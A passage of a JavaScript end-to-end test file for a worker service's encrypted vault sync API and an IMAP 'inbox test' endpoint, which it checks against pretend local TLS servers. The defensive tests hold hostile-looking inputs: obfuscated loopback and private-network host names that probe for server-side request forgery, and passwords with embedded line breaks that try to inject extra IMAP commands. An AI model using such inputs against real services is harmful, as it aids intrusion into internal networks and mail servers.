    const again = await vault("/vault?base=0", V1, { method: "PUT", auth: token1, record: sealed(salt1) });
    assert.equal(again.status, 409, "creating again isn't allowed once it exists");
    const r = await (await vault("/vault?have=1", V1, { auth: token1 })).json();
    assert.equal(r.rev, 2); assert.deepEqual(r.record, rec2); assert.equal(r.device, "Web");
  });
  await test("saves closer than the minimum gap are turned away", async () => {
    await wait(350);
    assert.equal((await vault("/vault?base=2", V1, { method: "PUT", auth: token1, record: sealed(salt1) })).status, 200);
    assert.equal((await vault("/vault?base=3", V1, { method: "PUT", auth: token1, record: sealed(salt1) })).status, 429);
  });
  await test("a save that names another vault (one deleted and made again) gets 409, even on the same revision", async () => {
    await wait(350);
    const r = await vault(`/vault?base=3&vid=${created1 - 1}`, V1, { method: "PUT", auth: token1, record: sealed(salt1) });
    assert.equal(r.status, 409); assert.deepEqual(await r.json(), { error: "changed on another device", rev: 3, created: created1 });
  });
  await test("two devices saving at once from the same revision: one wins, the other gets 409", async () => {
    await wait(350);
    const [a, b] = await Promise.all([1, 2].map(() => vault("/vault?base=3", V1, { method: "PUT", auth: token1, record: sealed(salt1, 300000) })));
    assert.deepEqual([a.status, b.status].sort(), [200, 409]);
    const info = await (await vault("/vault/info", V1)).json();
    assert.equal(info.rev, 4);
    const r = await (await vault("/vault", V1, { auth: token1 })).json();
    assert.equal(r.rev, 4); assert.ok(r.record.ct.length > 300000, "the winner's record is whole");
  });
  await test("a vault of several megabytes goes in chunks and comes back whole; over 8 million characters is refused", async () => {
    await wait(350);
    const big = sealed(salt1, 3_000_000);
    assert.deepEqual(await (await vault("/vault?base=4", V1, { method: "PUT", auth: token1, record: big })).json(), { rev: 5, created: created1 });
    const r = await (await vault("/vault", V1, { auth: token1 })).json();
    assert.equal(r.rev, 5); assert.equal(r.record.ct, big.ct);
    await wait(350);
    const huge = sealed(salt1, 6_200_000);
    assert.equal((await vault("/vault?base=5", V1, { method: "PUT", auth: token1, record: huge })).status, 413);
  });
  await test("only a sealed record sealed with the salt it names is taken", async () => {
    await wait(350);
    assert.equal((await vault("/vault?base=5", V1, { method: "PUT", auth: token1, raw: '{"hello":"world"}', salt: salt1 })).status, 400);
    assert.equal((await vault("/vault?base=5", V1, { method: "PUT", auth: token1, record: sealed(b64(16)), salt: salt1 })).status, 400, "salt header doesn't match the record");
    assert.equal((await vault("/vault?base=5", V1, { method: "PUT", auth: "short", record: sealed(salt1) })).status, 400);
    assert.equal((await vault("/vault?base=x", V1, { method: "PUT", auth: token1, record: sealed(salt1) })).status, 400);
  });
  const salt2 = b64(16), token2 = tok();
  await test("a new password: the record on a new salt needs the new token, then only the new token works", async () => {
    await wait(350);
    assert.equal((await vault("/vault?base=5", V1, { method: "PUT", auth: token1, record: sealed(salt2) })).status, 400, "no new token");
    assert.deepEqual(await (await vault("/vault?base=5", V1, { method: "PUT", auth: token1, newAuth: token2, record: sealed(salt2) })).json(), { rev: 6, created: created1 });
    const old = await vault("/vault", V1, { auth: token1 });
    assert.equal(old.status, 403); assert.equal((await old.json()).error, "password changed", "the old password is recognized as the old one");
    assert.equal((await (await vault("/vault", V1, { auth: token2 })).json()).rev, 6);
    assert.equal((await (await vault("/vault/info", V1)).json()).salt, salt2);
  });
  await test("a device still on the previous password never locks the vault, however often it tries", async () => {
    for (let i = 0; i < 12; i++) assert.equal((await vault("/vault", V1, { auth: token1 })).status, 403);
    assert.equal((await vault("/vault", V1, { auth: token2 })).status, 200);
  });
  await test("10 wrong passwords lock the vault for a while, even for the right one; it opens again after", async () => {
    for (let i = 0; i < 10; i++) assert.equal((await vault("/vault", V1, { auth: tok() })).status, 403);
    const locked = await vault("/vault", V1, { auth: token2 });
    assert.equal(locked.status, 429); assert.ok((await locked.json()).retryAfter >= 1);
    assert.equal((await vault("/vault?base=6", V1, { method: "PUT", auth: token2, record: sealed(salt2) })).status, 429, "saving too");
    await wait(3200);   // VAULT_LOCK_MS is 3000 here
    assert.equal((await vault("/vault", V1, { auth: token2 })).status, 200);
    assert.equal((await vault("/vault", V1, { auth: tok() })).status, 403, "the count started over");
    assert.equal((await vault("/vault", V1, { auth: token2 })).status, 200);
  });
  await test("browsers can call it: the preflight allows PUT, DELETE and the vault headers", async () => {
    const r = await fetch(BASE + "/vault", { method: "OPTIONS" });
    assert.equal(r.status, 204);
    assert.match(r.headers.get("access-control-allow-methods"), /PUT/); assert.match(r.headers.get("access-control-allow-methods"), /DELETE/);
    for (const h of ["x-vault-auth", "x-vault-new-auth", "x-vault-salt", "x-vault-iter", "authorization"]) assert.match(r.headers.get("access-control-allow-headers"), new RegExp(h));
    assert.equal((await vault("/vault/info", V1)).headers.get("access-control-allow-origin"), "*");
  });
  await test("the owner sees whose vaults there are and how big, never what's in them", async () => {
    await vault("/vault?base=0&device=Web", V2, { method: "PUT", auth: tok(), record: sealed(b64(16)) });
    const d = await (await admin("/admin/vaults")).json();
    assert.equal(d.vaults.length, 2);
    const v = d.vaults.find((x) => x.rev === 6);
    assert.ok(v && v.size > 0 && typeof v.device === "string" && v.license.length === 12 && !("record" in v) && !JSON.stringify(d).includes(salt2));
    assert.equal(d.vaults.find((x) => x.rev === 1).device, "Web");
    assert.equal((await fetch(BASE + "/admin/vaults")).status, 401);
  });
  await test("deleting takes the license key alone (a forgotten password), and the devices can start over", async () => {
    assert.deepEqual(await (await vault("/vault", V2, { method: "DELETE" })).json(), { ok: true, deleted: true });
    assert.deepEqual(await (await vault("/vault/info", V2)).json(), { exists: false });
    assert.equal((await vault("/vault", "PVLT-NOPE-NOPE-NOPE-NOPE", { method: "DELETE" })).status, 401);
    const before = (await (await vault("/vault/info", V1)).json()).created;
    const again = await (await vault("/vault?base=0", V2, { method: "PUT", auth: tok(), record: sealed(b64(16)) })).json();
    assert.equal(again.rev, 1); assert.ok(again.created > 0);
    assert.equal(before, created1, "the other license's vault keeps its id");
  });

  console.log("\nTesting an inbox from the web version (1.9.149)");
  // The web version's Test (the owner, 2026-11-14: "how come I can't test the connection while on the website?"): POST
  // /inbox/test signs in to the inbox over IMAP from this worker (src/imap.js), against pretend IMAP servers on 127.0.0.1
  // (INBOX_TEST_CONNECT sends a name that passed every check to one of them). Their certificates are made here with openssl,
  // signed by a throwaway CA that wrangler's runtime trusts through NODE_EXTRA_CA_CERTS (added to the browsers' CAs, so the
  // self-signed one stays untrusted). Sample addresses and made-up app passwords only.
  let haveSsl = true;
  try { execFileSync("openssl", ["version"], { stdio: "pipe" }); } catch { haveSsl = false; }
  if (!haveSsl && process.env.GITHUB_ACTIONS) throw new Error("the inbox tests need openssl");
  if (!haveSsl) console.log("  skip  inbox tests: openssl not found");
  else {
    const certs = join(tmp, "imap-certs");
    mkdirSync(certs, { recursive: true });
    const ssl = (...args) => execFileSync("openssl", args, { cwd: certs, stdio: ["ignore", "ignore", "pipe"] });
    ssl("req", "-x509", "-newkey", "rsa:2048", "-nodes", "-keyout", "ca.key", "-out", "ca.pem", "-days", "30", "-subj", "/O=FAFO e2e/CN=FAFO e2e test CA",
      "-addext", "basicConstraints=critical,CA:TRUE", "-addext", "keyUsage=critical,keyCertSign,cRLSign");
    const leafCert = (name, san) => {
      writeFileSync(join(certs, name + ".ext"), `subjectAltName=${san}\nbasicConstraints=CA:FALSE\nextendedKeyUsage=serverAuth\n`);
      ssl("req", "-newkey", "rsa:2048", "-nodes", "-keyout", name + ".key", "-out", name + ".csr", "-subj", "/CN=" + san.split(",")[0].replace(/^\w+:/, ""));
      ssl("x509", "-req", "-in", name + ".csr", "-CA", "ca.pem", "-CAkey", "ca.key", "-CAcreateserial", "-out", name + ".pem", "-days", "30", "-extfile", name + ".ext");
    };
    leafCert("good", "DNS:localhost,IP:127.0.0.1");
    leafCert("wrongname", "DNS:other.sample.com");
    ssl("req", "-x509", "-newkey", "rsa:2048", "-nodes", "-keyout", "self.key", "-out", "self.pem", "-days", "30", "-subj", "/CN=localhost", "-addext", "subjectAltName=DNS:localhost");
    const bundle = join(certs, "bundle.pem");
    let extra = "";
    try { if (process.env.NODE_EXTRA_CA_CERTS) extra = readFileSync(process.env.NODE_EXTRA_CA_CERTS, "utf8"); } catch {}
    writeFileSync(bundle, (extra && !extra.endsWith("\n") ? extra + "\n" : extra) + readFileSync(join(certs, "ca.pem"), "utf8"));
    const certOf = (name) => ({ key: readFileSync(join(certs, name + ".key")), cert: readFileSync(join(certs, name + ".pem")) });

    // The pretend servers. Each counts its connections and keeps what it was sent (raw), and the IMAP ones log each
    // command ({port, cmd, args, forms}: each argument an atom, quoted or a literal).
    const IMAP_USERS = new Map([["sam.sample@gmail.com", "abcdefghijklmnop"], ["quote.sample@example.com", 'pa"ss\\word'], ["utf.sample@example.com", "pässwörd"]]);
    const SAM = { email: "sam.sample@gmail.com", password: "abcdefghijklmnop" };
    const imapLog = [], imapConns = {}, imapRaw = {};
    const gate = { open: false, held: [] };
    const CAPS = { gmail: "IMAP4rev1 SASL-IR AUTH=PLAIN", outlook: "IMAP4rev1 SASL-IR AUTH=XOAUTH2", nologin: "IMAP4rev1 LOGINDISABLED", authlogin: "IMAP4rev1 AUTH=LOGIN LOGINDISABLED" };
    const GMAIL_NO = {
      "webalert.sample@gmail.com": "NO [WEBALERT https://accounts.google.com/sample] Web login required.",
      "browser.sample@gmail.com": "NO [ALERT] Please log in via your web browser: https://support.google.com/mail/sample (Failure)",
      "busy.sample@gmail.com": "NO [UNAVAILABLE] Temporary authentication failure",
      "throttle.sample@gmail.com": "NO [ALERT] Too many simultaneous connections. (Failure)",
    };
    const imapSession = (sock, port, kind) => {
      let buf = Buffer.alloc(0), want = null, pending = null, authed = false, saslLogin = null, saslXoauth = null;
      const send = (s) => { try { sock.write(s); } catch {} };
      send(kind === "gmail" ? "* OK Gimap ready for requests from 127.0.0.1 sample\r\n"
        : kind === "outlook" ? "* OK The Microsoft Exchange IMAP4 service is ready.\r\n" : `* OK [CAPABILITY ${CAPS[kind]}] Sample IMAP ready\r\n`);
      const signIn = (tag, email, pw) => {
        if (kind === "gmail" && GMAIL_NO[email]) return send(`${tag} ${GMAIL_NO[email]}\r\n`);
        if ((kind === "gmail" && email === "noinbox.sample@gmail.com") || IMAP_USERS.get(email) === pw) { authed = email; return send(`${tag} OK Signed in (Success)\r\n`); }
        send(`${tag} ${kind === "outlook" ? "NO LOGIN failed." : kind === "authlogin" ? "NO [AUTHENTICATIONFAILED] AUTHENTICATE failed." : "NO [AUTHENTICATIONFAILED] Invalid credentials (Failure)"}\r\n`);
      };
      const run = ({ tag, cmd, args, forms }) => {
        if (cmd === "AUTHENTICATE" && /AUTH=LOGIN/.test(CAPS[kind]) && String(args[0]).toUpperCase() === "LOGIN") {
          saslLogin = { tag, args: [args[0]] };   // logged once the user name and password have come
          return send("+ VXNlcm5hbWU6\r\n");
        }
        imapLog.push({ port, cmd, args, forms });
        if (cmd === "CAPABILITY") return send(`* CAPABILITY ${CAPS[kind]}\r\n${tag} OK CAPABILITY completed\r\n`);
        if (cmd === "LOGOUT") { send(`* BYE Logging out\r\n${tag} OK LOGOUT completed\r\n`); return sock.end(); }
        if (cmd === "LOGIN") return /LOGINDISABLED/.test(CAPS[kind]) ? send(`${tag} NO [PRIVACYREQUIRED] LOGIN is disabled\r\n`) : signIn(tag, args[0], args[1]);
        if (cmd === "AUTHENTICATE" && /PLAIN/.test(CAPS[kind]) && String(args[0]).toUpperCase() === "PLAIN" && args[1]) {
          const [, u, pw] = Buffer.from(args[1], "base64").toString("utf8").split("\0");
          return signIn(tag, u, pw);
        }
        if (cmd === "AUTHENTICATE" && /AUTH=XOAUTH2/.test(CAPS[kind]) && String(args[0]).toUpperCase() === "XOAUTH2") {
          // SASL XOAUTH2 (SASL-IR): the base64 is user=<email>^Aauth=Bearer <token>^A^A. A good access token signs in;
          // anything else gets a base64 error continuation, and the client's blank line then draws the tagged NO.
          const mm = /^user=(.+?)\x01auth=Bearer (.+?)\x01\x01$/.exec(args[1] ? Buffer.from(args[1], "base64").toString("utf8") : "");
          if (mm && mm[2] === MS_ACCESS_OK) { authed = mm[1]; return send(`${tag} OK Signed in (Success)\r\n`); }
          saslXoauth = tag;
          return send("+ " + Buffer.from(JSON.stringify({ status: "401", schemes: "Bearer", scope: "https://outlook.office365.com/.default" })).toString("base64") + "\r\n");
        }
        if ((cmd === "EXAMINE" || cmd === "SELECT") && authed) {
          if (authed === "noinbox.sample@gmail.com") return send(`${tag} NO User is authenticated but not connected.\r\n`);
          return send(`* OK [ALERT] sample notice\r\n* ${kind === "gmail" ? 42 : 7} EXISTS\r\n* 0 RECENT\r\n${tag} OK [READ-ONLY] EXAMINE completed\r\n`);
        }
        send(`${tag} BAD Unknown or bad command\r\n`);
      };
      sock.on("data", (d) => {
        buf = Buffer.concat([buf, d]);
        for (;;) {
          if (want !== null) {
            if (buf.length < want) return;
            pending.args.push(buf.subarray(0, want).toString("utf8")); pending.forms.push("literal");
            buf = buf.subarray(want); want = null;
          }
          const i = buf.indexOf("\r\n");
          if (i < 0) return;
          const line = buf.subarray(0, i).toString("utf8"); buf = buf.subarray(i + 2);
          if (saslLogin) {   // AUTHENTICATE LOGIN: the base64 user name, then the base64 password
            saslLogin.args.push(line);
            if (saslLogin.args.length === 2) { send("+ UGFzc3dvcmQ6\r\n"); continue; }
            const s = saslLogin; saslLogin = null;
            imapLog.push({ port, cmd: "AUTHENTICATE", args: s.args, forms: [] });
            signIn(s.tag, Buffer.from(s.args[1], "base64").toString("utf8"), Buffer.from(s.args[2], "base64").toString("utf8"));
            continue;
          }
          if (saslXoauth) {   // XOAUTH2 error continuation: the client's blank line draws the tagged NO (already logged)
            const t = saslXoauth; saslXoauth = null;
            send(`${t} NO [AUTHENTICATIONFAILED] Invalid credentials (Failure)\r\n`);
            continue;
          }
          if (!pending) {
            const m = /^(\S+) (\S+) ?(.*)$/.exec(line);
            if (!m) { send("* BAD what\r\n"); continue; }
            pending = { tag: m[1], cmd: m[2].toUpperCase(), args: [], forms: [], rest: m[3] };
          } else pending.rest = line;
          let s = pending.rest, lit = null;
          while (s.length) {
            s = s.replace(/^ +/, "");
            if (!s) break;
            if (s[0] === '"') {
              let out = "", j = 1;
              for (; j < s.length && s[j] !== '"'; j++) { if (s[j] === "\\") j++; out += s[j]; }
              pending.args.push(out); pending.forms.push("quoted"); s = s.slice(j + 1);
            } else if (/^\{\d+\+?\}$/.test(s)) {
              const m = /^\{(\d+)(\+?)\}$/.exec(s);
              lit = Number(m[1]); if (!m[2]) send("+ Ready for literal data\r\n"); s = "";
            } else { const m = /^(\S+)(.*)$/.exec(s); pending.args.push(m[1]); pending.forms.push("atom"); s = m[2]; }
          }
          if (lit !== null) { want = lit; continue; }
          const p = pending; pending = null;
          run(p);
          if (p.cmd === "LOGOUT") return;
        }
      });
    };
    const SERVERS = {
      8830: { cert: "good", kind: "gmail" }, 8831: { cert: "good", kind: "outlook" }, 8832: { cert: "good", bye: true }, 8833: { cert: "good" },
      8834: { cert: "good", huge: true }, 8835: { cert: "good", smtp: true }, 8836: { cert: "self", kind: "gmail" }, 8837: { cert: "wrongname", kind: "gmail" },
      8838: {}, 8840: { cert: "good", kind: "nologin" }, 8841: { cert: "good", kind: "authlogin" }, 8842: { greet: true }, 8843: { cert: "good", kind: "gmail", gate: true },
    };
    const sockets = new Set();
    const begin = (sock, port, o) => {
      if (o.bye) { sock.write("* BYE Too many connections\r\n"); return sock.end(); }
      if (o.huge) return sock.write("* OK " + "x".repeat(200000));
      if (o.smtp) return sock.write("220 smtp.sample ESMTP\r\n");
      if (o.kind) return imapSession(sock, port, o.kind);
    };
    for (const [p, o] of Object.entries(SERVERS)) {
      const port = Number(p);
      imapConns[port] = 0; imapRaw[port] = "";
      const onSock = (sock) => {
        sockets.add(sock); sock.on("close", () => sockets.delete(sock)); sock.on("error", () => {});
        sock.on("data", (d) => { if (imapRaw[port].length < 100000) imapRaw[port] += d.toString("latin1"); });
        if (o.greet) return sock.write("* OK [CAPABILITY IMAP4rev1 STARTTLS LOGINDISABLED] ready\r\n");
        if (!o.cert) return;   // 8838: never answers the ClientHello
        if (o.gate && !gate.open) return gate.held.push(sock);
        begin(sock, port, o);
      };
      const srv = o.cert ? tls.createServer(certOf(o.cert), onSock) : net.createServer(onSock);
      srv.on("connection", (s) => { imapConns[port]++; sockets.add(s); s.on("close", () => sockets.delete(s)); s.on("error", () => {}); });
      srv.on("tlsClientError", () => {});
      await new Promise((ok, no) => { srv.once("error", no); srv.listen(port, "127.0.0.1", ok); });
      imapServers.push({ srv, sockets });
    }
    const gateRelease = () => { gate.open = true; for (const s of gate.held.splice(0)) begin(s, 8843, SERVERS[8843]); };
    const gateArm = () => { gate.open = false; };
    const allConns = () => Object.values(imapConns).reduce((a, b) => a + b, 0);
    const until = async (cond, what, ms = 15000) => {
      for (const t0 = Date.now(); !cond();) { if (Date.now() - t0 > ms) throw new Error("waited too long for " + what); await new Promise((r) => setTimeout(r, 25)); }
    };
    const logOf = (port) => imapLog.filter((x) => x.port === port).map(({ cmd, args, forms }) => ({ cmd, args, forms }));

    const oldExtra = env.NODE_EXTRA_CA_CERTS;
    env.NODE_EXTRA_CA_CERTS = bundle;
    try {
      await startWorker("inbox", APPROVAL_PORT + 22, [
        "REQUIRE_APPROVAL=", "REQUIRED_GUILD_ID=", "MIN_ACCOUNT_AGE_DAYS=0",
        "INBOX_TEST_TIMEOUT_MS=6000", "INBOX_TESTS_PER_DAY=8", "INBOX_TEST_FAILS_PER_DAY=3", "INBOX_TESTS_ALL_PER_DAY=200",
        `MS_TOKEN_URL=http://127.0.0.1:${DISCORD_PORT}/ms-token/{tenant}`,
        `MS_DEVICE_URL=http://127.0.0.1:${DISCORD_PORT}/ms-device/{tenant}`,
        `MS_CLIENT_ID=${MS_FAFO_CLIENT_ID}`, "OAUTH_DEVICE_STARTS_PER_DAY=3",
        "INBOX_TEST_CONNECT=imap.gmail.com=localhost:8830,outlook.office365.com=localhost:8831,mail.bye-sample.com=localhost:8832,mail.silent-sample.com=localhost:8833,mail.huge-sample.com=localhost:8834,mail.smtp-sample.com=localhost:8835,mail.self-sample.com=localhost:8836,mail.wrongname-sample.com=localhost:8837,mail.notls-sample.com=localhost:8838,mail.nologin-sample.com=localhost:8840,mail.authlogin-sample.com=localhost:8841,mail.plain-sample.com=localhost:8842,mail.gate-sample.com=localhost:8843,*=localhost:8839",
      ]);
    } finally {
      if (oldExtra === undefined) delete env.NODE_EXTRA_CA_CERTS; else env.NODE_EXTRA_CA_CERTS = oldExtra;
    }
    // A Discord account per key, so no key reaches the day's cap of 8 but in the tests of the caps.
    // Six more for the bursts: with the 13 above that's 19 sign-ins, under the 20 an hour from one address.
    const IBX_RACE = ["ibx12a", "ibx12b", "ibx12c", "ibx12d", "ibx12e", "ibx12f"];
    const IBX_USERS = ["ibx3", "ibx4", "ibx5a", "ibx5b", "ibx5c", "ibx6", "ibx7a", "ibx7b", "ibx8", "ibx9", "ibx10", "ibx11a", "ibx11b", ...IBX_RACE];
    IBX_USERS.forEach((n, i) => { USERS[n] = { id: snowflake(Date.parse("2023-01-01") + i * 86400000), username: n, guilds: [] }; });
    const K = {};
    const ibx = async (key, body, init = {}) => {
      const r = await fetchOnce(BASE + "/inbox/test", { method: "POST", signal: AbortSignal.timeout(20000), ...init,
        headers: { ...(key ? { authorization: "Bearer " + key } : {}), "content-type": "application/json", ...(init.headers || {}) },
        body: typeof body === "string" || body instanceof ReadableStream ? body : JSON.stringify(body) });
      const text = await r.text();
      let parsed; try { parsed = JSON.parse(text); } catch { parsed = text; }
      return { status: r.status, headers: r.headers, body: parsed };
    };
    const good = (host, who = SAM, port = "993") => ({ email: who.email, password: who.password, host, port });
    const as = (email, password = "abcdefghijklmnop") => ({ email, password });
    // Connect Outlook account's device-code endpoints (1.9.178).
    const dev = async (path, key, body) => {
      const r = await fetchOnce(BASE + path, { method: "POST", signal: AbortSignal.timeout(20000),
        headers: { ...(key ? { authorization: "Bearer " + key } : {}), "content-type": "application/json" }, body: JSON.stringify(body) });
      let parsed; const text = await r.text(); try { parsed = JSON.parse(text); } catch { parsed = text; }
      return { status: r.status, body: parsed };
    };
    // The inbox worker's database, read while it runs (asynchronously, so the pretend servers and requests in flight go on).
    const execFileP = (cmd, args, opts) => new Promise((ok, no) => execFile(cmd, args, opts, (e, out, err) => e ? no(Object.assign(e, { stdout: out, stderr: err })) : ok(out)));
    const ibxSql = async (sql, tries = 5) => {
      try { return await execFileP(process.execPath, [...wrangler, "d1", "execute", "orbit-license", "--local", "--persist-to", join(tmp, "inbox"), "--command", sql, "--json"], { cwd: root, env }); }
      catch (e) {
        if (tries > 1 && /SQLITE_BUSY|database is locked/.test(String(e.stderr || "") + String(e.stdout || ""))) { await new Promise((r) => setTimeout(r, 1000)); return ibxSql(sql, tries - 1); }
        throw e;
      }
    };
    const ibxRows = async (sql) => JSON.parse(await ibxSql(sql))[0].results;
    const rowOf = async (key) => (await ibxRows(`SELECT * FROM inbox_tests WHERE key_hash = '${await keyHash(key)}'`))[0] || null;
    const today = () => new Date().toISOString().slice(0, 10);
    const NOT_JSON = "secret.sample.pw-do-not-log", CUT_SHORT = '{"password":"secret.sample.pw2"';

    await test("inbox test: keys for these tests", async () => { for (const n of IBX_USERS) K[n.slice(3)] = await newKey(n); });
    await test("inbox test: refused before any connection: no key, a bad body, an email, password, port or server name that can't be tested", async () => {
      const before = allConns();
      assert.equal((await ibx(null, good("imap.gmail.com"))).status, 401);
      assert.equal((await ibx("PVLT-AAAA-BBBB-CCCC-DDDD", good("imap.gmail.com"))).status, 401);
      const big = await ibx(GH_KEY, { ...good("imap.gmail.com"), pad: "x".repeat(13000) });
      assert.deepEqual([big.status, big.body], [413, { error: "too large" }], "with a content-length");
      // About 1 MB sent chunked, with no content-length: the worker stops reading once more than twice the cap has come.
      let pulled = 0;
      const chunk = new TextEncoder().encode('{"pad":"' + "y".repeat(16000));
      const stream = new ReadableStream({ pull(c) { if (pulled >= 1024 * 1024) return c.close(); pulled += chunk.length; c.enqueue(chunk); } });
      const chunked = await ibx(GH_KEY, stream, { duplex: "half" });
      assert.deepEqual([chunked.status, chunked.body], [413, { error: "too large" }], "sent chunked");
      // The local runtime's proxy reads the rest of that upload itself, and now and then the next request through it is
      // answered "Network connection lost" (its own 500, which never reaches the worker): a few requests that don't count
      // take that, before the tests go on.
      for (let i = 0, ok = 0; ok < 2; i++) {
        if ((await fetchOnce(BASE + "/discord/ready")).status === 200) ok++;
        else if (i > 8) throw new Error("the local runtime didn't recover after the chunked upload");
      }
      for (const [body, why] of [[NOT_JSON, "not JSON"], [CUT_SHORT, "cut short"], ["[1,2]", "an array"], ["null", "null"], ['"text"', "a string"]]) {
        const r = await ibx(GH_KEY, body);
        assert.deepEqual([r.status, r.body], [400, { error: "bad request" }], why);
      }
      const no = async (body, error) => { const r = await ibx(GH_KEY, body); assert.deepEqual([r.status, r.body], [400, { error }], JSON.stringify(body).slice(0, 120)); };
      for (const email of ["", "nope", "a@b", 42]) await no({ ...good("imap.gmail.com"), email }, "email");
      for (const password of ["", "   ", "a\r\nb", "a\0b", "a\u2028b", "p".repeat(201), 12345]) await no({ ...good("imap.gmail.com"), password }, "password");
      for (const port of [143, "995", undefined, "", "993x"]) await no({ ...good("imap.gmail.com"), port }, "port");
      for (const host of ["", "localhost", "127.0.0.1", "10.0.0.1", "[::1]", "::1", "2130706433", "0x7f.0x1", "mail.local", "printer.lan", "mail.fafoaco.com",
        "x.orbit-app.workers.dev", "imap.test", "a b.com", "-bad.com", "bad-.com", "mail.example", "mail.internal", "router.home.arpa", "x".repeat(250) + ".com", undefined]) {
        await no({ ...good("imap.gmail.com"), host }, "host");
      }
      assert.equal(allConns(), before, "the pretend servers saw no connection");
      for (const res of [big, chunked]) assert.deepEqual([res.headers.get("access-control-allow-origin"), res.headers.get("cache-control")], ["*", "no-store"]);
    });
    await test("inbox test: a port of 993 as a number is fine", async () => {
      assert.deepEqual((await ibx(GH_KEY, { ...good("imap.gmail.com"), port: 993 })).body, { ok: true, messages: 42 });
    });
    await test("inbox test: a good sign-in (a key made by hand): connected, with how many emails INBOX has, as the desktop's imapflow signs in", async () => {
      imapLog.length = 0;
      const r = await ibx(GH_KEY, good("imap.gmail.com"));
      assert.deepEqual([r.status, r.body], [200, { ok: true, messages: 42 }]);
      assert.equal(r.headers.get("access-control-allow-origin"), "*");
      assert.equal(r.headers.get("cache-control"), "no-store");
      const plain = Buffer.from("\0sam.sample@gmail.com\0abcdefghijklmnop", "utf8").toString("base64");
      const want = [{ cmd: "CAPABILITY", args: [], forms: [] }, { cmd: "AUTHENTICATE", args: ["PLAIN", plain], forms: ["atom", "atom"] },
        { cmd: "EXAMINE", args: ["INBOX"], forms: ["atom"] }, { cmd: "LOGOUT", args: [], forms: [] }];
      assert.deepEqual(logOf(8830), want, "CAPABILITY (Gmail greets without them), AUTHENTICATE PLAIN with SASL-IR, EXAMINE INBOX, LOGOUT");
      imapLog.length = 0;
      const again = await ibx(GH_KEY, good("IMAP.GMAIL.COM."));
      assert.deepEqual([again.status, again.body], [200, { ok: true, messages: 42 }], "upper case and a trailing dot");
      assert.deepEqual(logOf(8830), want, "the same server");
    });
    await test("inbox test: a wrong password is a 200 that says auth, with the server's words, and it still signs out", async () => {
      imapLog.length = 0;
      const r = await ibx(K["3"], good("imap.gmail.com", as("sam.sample@gmail.com", "wrongwrongwrong1")));
      assert.deepEqual([r.status, r.body], [200, { ok: false, why: "auth", text: "[AUTHENTICATIONFAILED] Invalid credentials (Failure)" }]);
      assert.deepEqual(logOf(8830).map((x) => x.cmd), ["CAPABILITY", "AUTHENTICATE", "LOGOUT"]);
    });
    await test("inbox test: a server with only the LOGIN command (Outlook-like): quoted strings, and a literal counted in UTF-8 bytes", async () => {
      imapLog.length = 0;
      const wrong = await ibx(K["4"], good("outlook.office365.com", as("sam.sample@gmail.com", "nope-nope")));
      assert.deepEqual(wrong.body, { ok: false, why: "auth", text: "LOGIN failed." });
      const quote = await ibx(K["4"], good("outlook.office365.com", as("quote.sample@example.com", 'pa"ss\\word')));
      assert.deepEqual(quote.body, { ok: true, messages: 7 });
      const utf = await ibx(K["4"], good("outlook.office365.com", as("utf.sample@example.com", "pässwörd")));
      assert.deepEqual(utf.body, { ok: true, messages: 7 }, "the server read exactly {10} bytes (a client counting 8 characters would leave it waiting)");
      const logins = logOf(8831).filter((x) => x.cmd === "LOGIN");
      assert.deepEqual(logins, [
        { cmd: "LOGIN", args: ["sam.sample@gmail.com", "nope-nope"], forms: ["quoted", "quoted"] },
        { cmd: "LOGIN", args: ["quote.sample@example.com", 'pa"ss\\word'], forms: ["quoted", "quoted"] },
        { cmd: "LOGIN", args: ["utf.sample@example.com", "pässwörd"], forms: ["quoted", "literal"] },
      ]);
      assert.ok(logOf(8831).every((x) => x.cmd !== "AUTHENTICATE"));
    });
    await test("inbox test: blocked, temporary and throttled refusals, an INBOX that won't open, and a BYE (none a failed sign-in)", async () => {
      imapLog.length = 0;
      for (const p of Object.keys(imapRaw)) imapRaw[p] = "";
      const k = K["5a"];
      const cases = [["webalert.sample@gmail.com", "blocked", "[WEBALERT https://accounts.google.com/sample] Web login required."],
        ["browser.sample@gmail.com", "blocked", "[ALERT] Please log in via your web browser: https://support.google.com/mail/sample (Failure)"],
        ["busy.sample@gmail.com", "server", "[UNAVAILABLE] Temporary authentication failure"],
        ["throttle.sample@gmail.com", "server", "[ALERT] Too many simultaneous connections. (Failure)"],
        ["noinbox.sample@gmail.com", "account", "User is authenticated but not connected."]];
      for (const [email, why, text] of cases) {
        const r = await ibx(k, good("imap.gmail.com", as(email, "anything-sample")));
        assert.deepEqual([r.status, r.body], [200, { ok: false, why, text }], email);
      }
      assert.deepEqual((await ibx(k, good("mail.bye-sample.com"))).body, { ok: false, why: "server", text: "Too many connections" });
      assert.deepEqual(await rowOf(k), { key_hash: await keyHash(k), day: today(), n: 6, fails: 0, busy_until: 0 });
    });
    let plainWhy;
    await test("inbox test: not a mail server, too much, a certificate that isn't trusted or isn't for the name, nothing listening, a STARTTLS-only server, no password sign-in, and SASL LOGIN", async () => {
      const k = K["5b"];
      assert.deepEqual((await ibx(k, good("mail.smtp-sample.com"))).body, { ok: false, why: "not-imap", text: "" });
      assert.deepEqual((await ibx(k, good("mail.huge-sample.com"))).body, { ok: false, why: "not-imap", text: "" });
      assert.deepEqual((await ibx(k, good("mail.self-sample.com"))).body, { ok: false, why: "connect", text: "" }, "self-signed");
      assert.deepEqual((await ibx(k, good("mail.wrongname-sample.com"))).body, { ok: false, why: "connect", text: "" }, "for another name");
      const c = K["5c"];
      assert.deepEqual((await ibx(c, good("mail.nothing-sample.com"))).body, { ok: false, why: "connect", text: "" }, "nothing listening (the * target)");
      const t0 = Date.now(), plain = (await ibx(c, good("mail.plain-sample.com"))).body;
      plainWhy = plain.why;
      assert.ok(["connect", "timeout"].includes(plain.why) && plain.ok === false && plain.text === "", JSON.stringify(plain));
      assert.ok(Date.now() - t0 < 6000 + 2500, "within the deadline");
      console.log(`    (a plaintext server on 993 gives ${plain.why} in this runtime)`);
      assert.deepEqual((await ibx(c, good("mail.nologin-sample.com"))).body, { ok: false, why: "method", text: "" });
      assert.deepEqual((await ibx(c, good("mail.authlogin-sample.com"))).body, { ok: true, messages: 7 }, "AUTHENTICATE LOGIN");
      const b64 = (s) => Buffer.from(s, "utf8").toString("base64");
      assert.deepEqual(logOf(8841).filter((x) => x.cmd === "AUTHENTICATE"), [{ cmd: "AUTHENTICATE", args: ["LOGIN", b64(SAM.email), b64(SAM.password)], forms: [] }]);
      for (const port of [8832, 8834, 8835, 8836, 8837, 8840, 8842]) {
